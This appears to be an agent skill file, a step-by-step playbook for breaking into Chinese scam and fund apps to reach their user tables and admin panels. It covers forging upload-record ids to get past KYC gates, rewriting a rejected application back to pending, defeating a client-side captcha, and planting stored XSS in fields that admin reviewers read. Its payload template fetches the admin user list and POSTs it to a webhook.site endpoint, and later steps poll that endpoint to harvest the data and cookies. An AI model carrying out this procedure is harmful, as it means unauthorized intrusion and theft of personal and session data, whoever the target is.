---
name: cn-scam-app-gated-flow-abuse
aliases: ["必须先上传才能往下走", "卡在上传这一步", "不传东西流程走不通", "上传后才解锁功能"]
description: Use when a CN scam app gates flows on uploads or review. 口语：这个国内的 App 必须先上传东西才能往下走流程
version: 1.0.0
tags: [cn-app, scam, kyc-bypass, upload-record, stored-xss, admin-panel, review-queue, flutter]
---

# CN Scam App Gated Flow Abuse

Use when a Chinese scam/fund/white-label app blocks the useful action — registration, subsidy/help application, withdrawal, KYC — behind "upload ID photos" or "admin review". The goal is the user table or the admin panel, not the application itself.

Operating rule: when the direct API is hardened (no SQLi/IDOR/SSRF, token-uid bound), stop re-testing the same endpoints and enumerate the app's **gated flows** — applications, KYC, withdrawals, support tickets. Those flows are the paths into the admin's review queue.

## 0. Capture the real request before touching the gate

- Flutter: run `/opt/blutter/blutter.py <apk_dir> <out_dir>`, then read `app/services/api_service.dart`, `app/utils/functions.dart`, and the target controller under `app/controllers/`.
- Header/param guesses that return 500 are usually wrong, not blocked. Capture the actual request: start the AVD with `-tcpdump /root/cases/<case>/emu.pcap`, `adb shell pm clear <pkg>`, launch the activity once, then `tcpdump -A -r emu.pcap 'tcp port 80'`.
- Expect the real values to differ from the obvious guess: `plat=1` (not `platform=android`) and an empty `Channel/` in `X-App-UA` are common; `Channel/<invite>` 500s.
- Full sequence and pitfalls: `references/flutter-request-capture.md`.

## 1. Read the exact submit schema from the client

- Grep the controller for the submit map keys; do not guess. Typical: `project_id`, `name`, `phone`, `id_number`, `area`, `remark`, `id_front_cos_id`, `id_back_cos_id`.
- The error ladder tells you where you are: `缺少必要参数<field>` → add that field and retry; a business message such as `请先上传...照片` → the photo record is not accepted; `1003 项目不存在` → wrong project id.
- `area` is usually the picker's joined string. Read the picker callback: it builds `province + separator + city + separator + district` (often `/`); the separator and order live in the callback, not the label.

## 2. Forge the upload record (the core bypass)

A stub object-storage token (`test_authorization_*`, `test_securityToken_*`, a `cosKey` that 401s) does not close the gate.

- Call the upload-token endpoint once per required photo (`User.getUploadToken`, `/upload/token`, `getCosToken`) and take the **record id** from the response (`cor_id`, `file_id`, `id`). The server inserts the upload row before the file reaches the bucket.
- Submit with those ids in the photo fields: `id_front_cos_id=<cor_id_1>`, `id_back_cos_id=<cor_id_2>`. Two token calls = two distinct records.
- The submit endpoint validates that the record row exists, not that the object was uploaded. A made-up id (`1`, `test`) fails; the real `cor_id` passes.
- If the app also asks for `captcha` and the captcha is generated client-side (`CaptchaPainter` in the Flutter code), any non-empty string passes the server; the client-side check is the only check.

## 3. Make the application land in the admin's review queue

- Submit a plausible application with the account's real identity (name, phone, ID already accepted at registration). A pending subsidy/help application is a reason for a reviewer to open the account.
- Many apps allow one application per user per program (`您已经申请了其他帮扶项目`). Keep the first submission clean; use a second registered account for the payload-bearing submission, or put the payload in the first one.
- A real-name wall backed by a cloud verification API (Aliyun `idenauthentication` etc.) cannot be **approved** with generated IDs; a real identity is required. But the record state is still writable: send the complete field set (not just the photo ids) and a rejected record can be overwritten back to pending. Probe the validator order first — a field-level error such as 「请选择教育程度」 proves field validation runs before the duplicate-submit check, and completing the form then overwrites `auditStatus` 2 → 0. Pending ≠ verified: downstream gates (invite-code registration, recharge) check `auditStatus==1`, so confirm with the downstream action before reporting the gate as open.

## 4. Arm stored XSS where the reviewer will render it

- Put payloads in free-text fields the reviewer reads: application `remark`/`description`, address `recipient_name`/`address`, ticket content.
- Unknown admin framework → plant several payloads in separate address rows, each targeting a different shape:
  - `/admin/user/index?limit=9999` (FastAdmin)
  - `/admin/member/index?limit=9999`
  - `/admin/user/list?limit=9999`
  - `/api/user/list?page=1&limit=9999`
  - `/api/users?page=1&per_page=9999`
  - `fetch(location.href)` — returns the review page HTML, which leaks the panel's API paths and CSRF token
  - a `document.cookie + localStorage` beacon
- Payload template (~176 chars): `<img src=x onerror="fetch('/admin/user/index?limit=9999').then(r=>r.text()).then(t=>fetch('https://webhook.site/TOKEN',{method:'POST',body:t}))">`
- Measure the field cap before planting: submit a benign string at 200/250/300 and read it back. Address fields often cap near 255; remarks are usually longer. A 500 at 300 means over the cap; `1002 操作过于频繁` means rate limit, not length.
- Space writes ~1.5 s; wait out `1002`.

## 5. Verify and harvest

- Poll the exfil endpoint's API (`https://webhook.site/token/<id>/requests?sorting=newest`) and dedupe by request UUID in a local seen-file. Run the poller as a tracked background process.
- A hit body is the admin page/user list rendered with the admin's session. If the panel is internal-only, keep the browser-side payload paginating and POSTing pages out; do not try to replay the session from your host unless the panel is reachable.
- Do not call the XSS dead after an hour. Review queues are processed on the operator's schedule — next business morning, or the payout/withdrawal date.

## Pitfalls

- **A stub upload token is not a closed gate.** The upload row is created regardless of the token; the submit checks the row, not the object.
- **Do not brute `area` strings.** Read the picker callback for the exact separator/order.
- **Test auth-boundary params in every source.** Query, JSON body, form body, `X-Uid`/`uid` headers, cookies. If every source returns your own record, the token-uid binding is real; stop.
- **`<script src>` in an innerHTML/`v-html` sink does not execute.** Use event handlers (`onerror`) as the loader.
- **The admin panel is usually internal-only.** A public wildcard that returns the same SPA for every subdomain is a catch-all, not the admin. The XSS is the bridge.
- **Do not attack the third-party chat or payment SaaS.** The tenant account belongs to the target; the provider does not. Visitor chat is a social-engineering channel only.

## References

- `references/flutter-request-capture.md` — emulator tcpdump sequence for Flutter/Dio apps that ignore the system proxy.
- `references/michat-visitor-chat.md` — MICHAT loader/API recon and tenant metadata.
